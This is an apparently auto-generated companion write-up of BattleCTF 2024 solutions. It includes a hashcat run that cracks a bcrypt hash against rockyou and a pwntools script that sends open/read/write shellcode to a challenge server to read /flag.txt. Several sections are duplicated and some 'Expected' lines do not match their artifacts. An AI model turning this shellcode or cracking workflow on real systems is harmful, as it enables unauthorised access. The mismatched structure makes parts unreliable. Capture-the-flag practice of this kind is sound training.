# BattleCTF 2024

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-08E803CAFC5B0C4E`
> Repository: theMcSam/battleCTF-writeups
> Original path: battleCTF2024/Readme.md
> Source: https://github.com/theMcSam/battleCTF-writeups/blob/4d123ce06c9faee892f3eb3b44b675f2c57f550f/battleCTF2024/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** BattleCTF 2024
**Difficulty:** 

## Description

Upon joining the discord server and nagivating to the #announcements channel we obtain the flag. Flag: <REDACTED_FLAG>

## Concept

Upon joining the discord server and nagivating to the #announcements channel we obtain the flag. Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for BattleCTF 2024 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Invite Code
- Universe
- Universe (command 2)

## Tools

python, pwntools, checksec, file, hashcat, john, cyberchef, ghidra, audacity

## Phases

### analysis: Invite Code

This challenge was a bit tricky because many i overlooked the message in the #notification channel before the CTF began. Luckily, after sometime i discovered it. First thing i did was to pick up the encoded data and place it into cyberchef. We can see that the data provided was a hex dump and cyberchef decoded it successfully resulting in a contatenation of base64 string and a link. The base64 string just leads us to the Rick Roll video in YouTube and so that isn't vert relevant. The other link

Documented artifact:
mcsam@0x32:~/Desktop/ctf/AfricaBattleCTF$ gunzip download.gz 
mcsam@0x32:~/Desktop/ctf/AfricaBattleCTF$ cat download
b'\xac\xed\x00\x05t(\x83

	
		battlectf
		$2a$12$ecui1lTmMWKRMR4jd44kfOkPx8leaL0tKChnNid4lNAbhr/YhPPxq
		05 5F 26 74 9B 8D D7 09 49 EB 61 94 5D 07 7D 13 AA E8 75 CD 6A 1E 79 12 DA 1E 8A E7 2F 5F DB 87 E4 0D D2 13 E4 82 EE 10 AC A7 3A BF 54 B2 A4 A5 36 EA 2C 16 00 89 AE B8 22 0B F5 18 CA 03 32 C8 C6 6B 58 80 EC 70 77 6E 16 5C 56 82 6F AD 0B C5 97 69 E9 B8 4E 54 90 95 BB 4D ED 87 99 98 BF EC D4 E2 8A 0D C5 76 03 89 A6 11 AB 73 67 A0 75 AE 3C 84 B6 5D 21 03 71 B8 D9 A0 3B 62 C0 5B 12 DA 5C 91 87 19 63 02 A4 3B 04 9F E0 AD 75 3E 35 C3 FB 1B 5E CB F0 5A A7 8B DF 00 8B DC 88 24 EF F4 EE CE 5C 3B F3 20 10 C2 52 DF 57 D2 59 5E 3E 46 D0 85 10 89 AC 09 07 EF C5 EE 1D 2F 89 1D 83 51 C6 52 38 13 2A D0 20 66 6D 52 B1 93 1B 21 06 9F E5 00 B7 AB 30 EB 98 7F CB 80 17 36 16 EF 73 BB 59 60 E4 4B F0 8A BD FF 85 A1 37 5D 4E C0 91 92 F2 68 C5 20 68 A0 A7 84 EB
	
\r\n\r\

**Expected:** mcsam@0x32:~/Desktop/ctf/AfricaBattleCTF$ file download.gz 
download.gz: gzip compressed data, last modified: Fri Oct  4 11:25:31 2024, max compression, original size modulo 2^32 1081
...
mcsam@0x32:~/Desktop/ctf/AfricaBattleCTF$ hashcat -m 3200 hashes ~/Downloads/rockyou.txt 
...
$2a$12$ecui1lTmMWKRMR4jd44kfOkPx8leaL0tKChnNid4lNAbhr/YhPPxq:nohara

### analysis: Universe

For this pwn challenge we were proivded with a ELF binary universe. I run checksec on the file to get a security overview of the file. This is an x64 little endian exucutable with NX and PIE enabled. Next thing was to run the binary to see it's functionality before diving into any sorts of static or dynamic analysis techniques. After this, i opened it up in Ghidra to view the decompilation and better understand how the universe executable was working. As always, i analyse the main function first

```python
from pwn import *

context.clear(arch="amd64")

shellcode = shellcraft.linux.openat(-1, "/flag.txt")
shellcode += shellcraft.linux.read('rax', 'rsp', 100)
shellcode += shellcraft.linux.write(1, 'rsp', 100)

assembled_shellcode = asm(shellcode)
padding_size = 4096 - len(assembled_shellcode)
payload = assembled_shellcode + b'\x90' * padding_size

def main():
    io = remote("challenge.bugpwn.com",1004)
    io.sendline(payload)
    io.interactive()

if __name__ == "__main__":
    main()
```

**Expected:** we see that data is read into pcVar1 and the loop only breaks when the 0x1000 bytes is full.

### analysis: Universe (command 2)

For this pwn challenge we were proivded with a ELF binary universe. I run checksec on the file to get a security overview of the file. This is an x64 little endian exucutable with NX and PIE enabled. Next thing was to run the binary to see it's functionality before diving into any sorts of static or dynamic analysis techniques. After this, i opened it up in Ghidra to view the decompilation and better understand how the universe executable was working. As always, i analyse the main function first

Documented artifact:
mcsam@0x32:~/Desktop/ctf/AfricaBattleCTF/pwn/universe$ python3 read.py 
...
Africa battleCTF 2024
By its very subject, cosmology flirts with metaphysics. Because how can we study an object from which we cannot extract ourselves? Einstein had this audacity and the Universe once again became an object of science. Without losing its philosophical dimension.
What do you think of the universe?
<REDACTED_FLAG>
\xa3p[*] Got EOF while reading in interactive

**Expected:** we see that data is read into pcVar1 and the loop only breaks when the 0x1000 bytes is full.

## Source

- Repository: `theMcSam/battleCTF-writeups`
- Path: `battleCTF2024/Readme.md`
- Commit: `4d123ce06c9faee892f3eb3b44b675f2c57f550f`
- URL: https://github.com/theMcSam/battleCTF-writeups/blob/4d123ce06c9faee892f3eb3b44b675f2c57f550f/battleCTF2024/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
